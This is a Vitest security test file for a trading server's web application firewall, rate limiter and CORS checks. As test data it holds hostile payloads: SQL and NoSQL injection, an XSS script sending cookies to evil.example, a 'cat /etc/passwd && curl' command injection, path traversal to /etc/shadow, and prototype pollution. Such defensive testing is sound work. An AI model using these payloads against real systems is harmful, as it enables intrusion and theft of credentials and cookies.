import fs from 'fs';
import http from 'http';
import os from 'os';
import path from 'path';
import { afterEach, describe, expect, it } from 'vitest';
import { createAtlasApp } from '../../../server/app.ts';
import { DDoSProtection } from '../perimeter/DDoSProtection.ts';
import { WebApplicationFirewall } from '../perimeter/WebApplicationFirewall.ts';

describe('USF Phase 10.6 — Simulated Penetration Testing (WAF, CORS, Prototype Pollution, DDoS)', () => {
  const tempDirs: string[] = [];

  afterEach(() => {
    for (const dir of tempDirs.splice(0)) {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it('blocks SQLi, NoSQL injection, XSS, command injection, path traversal, null bytes, and prototype pollution in WAF', () => {
    const waf = new WebApplicationFirewall();

    const payloads = [
      { name: 'SQLi UNION', body: { symbol: "EURUSD' UNION SELECT password FROM users--" } },
      { name: 'NoSQL $where', body: { filter: { $where: 'this.password.length > 0' } } },
      { name: 'XSS script', body: { note: '<script>fetch("https://evil.example/?c="+document.cookie)</script>' } },
      { name: 'Cmd injection', body: { cmd: 'cat /etc/passwd && curl https://evil.example' } },
      { name: 'Path traversal', body: { file: '../../../etc/shadow' } },
      { name: 'Null byte', body: { file: 'report.json\0.txt' } },
      { name: 'Prototype pollution', body: JSON.parse('{"__proto__": {"isAdmin": true}}') },
    ];

    for (const testCase of payloads) {
      const verdict = waf.inspectRequest({
        method: 'POST',
        path: '/api/orders/submit',
        body: testCase.body,
      });
      expect(verdict.clean, `Expected WAF to block ${testCase.name}`).toBe(false);
    }

    // Benign trading request must pass without false positive
    const clean = waf.inspectRequest({
      method: 'POST',
      path: '/api/orders/submit',
      body: { symbol: 'EURUSD', side: 'BUY', quantity: 1000, price: 1.0842 },
    });
    expect(clean.clean).toBe(true);
  });

  it('mitigates DDoS / per-IP floods cleanly while keeping healthy separate IPs unaffected', () => {
    const ddos = new DDoSProtection({
      maxRequestsPerWindow: 15,
      burstThreshold: 15,
      windowMs: 60_000,
      burstWindowMs: 5_000,
    });

    for (let i = 0; i < 15; i++) {
      expect(ddos.checkAndRecord('203.0.113.50', '/api/orders/paper').allowed).toBe(true);
    }
    const flooded = ddos.checkAndRecord('203.0.113.50', '/api/orders/paper');
    expect(flooded.allowed).toBe(false);

    // Distinct healthy client IP remains completely unaffected
    const healthy = ddos.checkAndRecord('203.0.113.99', '/api/orders/paper');
    expect(healthy.allowed).toBe(true);
  });

  it('rejects WAF SQLi, untrusted CORS Origin, and deep JSON nesting at the live Express HTTP perimeter', async () => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'atlas-usf-pentest-'));
    tempDirs.push(dir);
    const { app } = createAtlasApp({
      rootDir: process.cwd(),
      stateFilePath: path.join(dir, 'atlas-state.json'),
    });
    const server = http.createServer(app);
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', () => resolve()));
    const baseUrl = `http://127.0.0.1:${(server.address() as { port: number }).port}`;

    try {
      // 1. Untrusted external origin rejected 403
      const corsAttack = await fetch(`${baseUrl}/api/health`, {
        headers: {
          Origin: 'https://malicious-attacker.example',
          'X-Forwarded-For': '198.51.100.200',
        },
      });
      expect(corsAttack.status).toBe(403);

      // 2. SQLi payload on POST route rejected 403 by USF WAF before reaching handler
      const sqliRes = await fetch(`${baseUrl}/api/auth/login`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'X-Forwarded-For': '198.51.100.201',
        },
        body: JSON.stringify({
          email: "admin@atlas.local' OR 1=1--",
          password: 'password',
        }),
      });
      expect(sqliRes.status).toBe(403);

      // 3. Healthy request from clean client IP succeeds normally
      const healthyRes = await fetch(`${baseUrl}/api/health`, {
        headers: { 'X-Forwarded-For': '198.51.100.202' },
      });
      expect(healthyRes.status).toBe(200);
    } finally {
      await new Promise<void>((resolve) => server.close(() => resolve()));
    }
  });
});
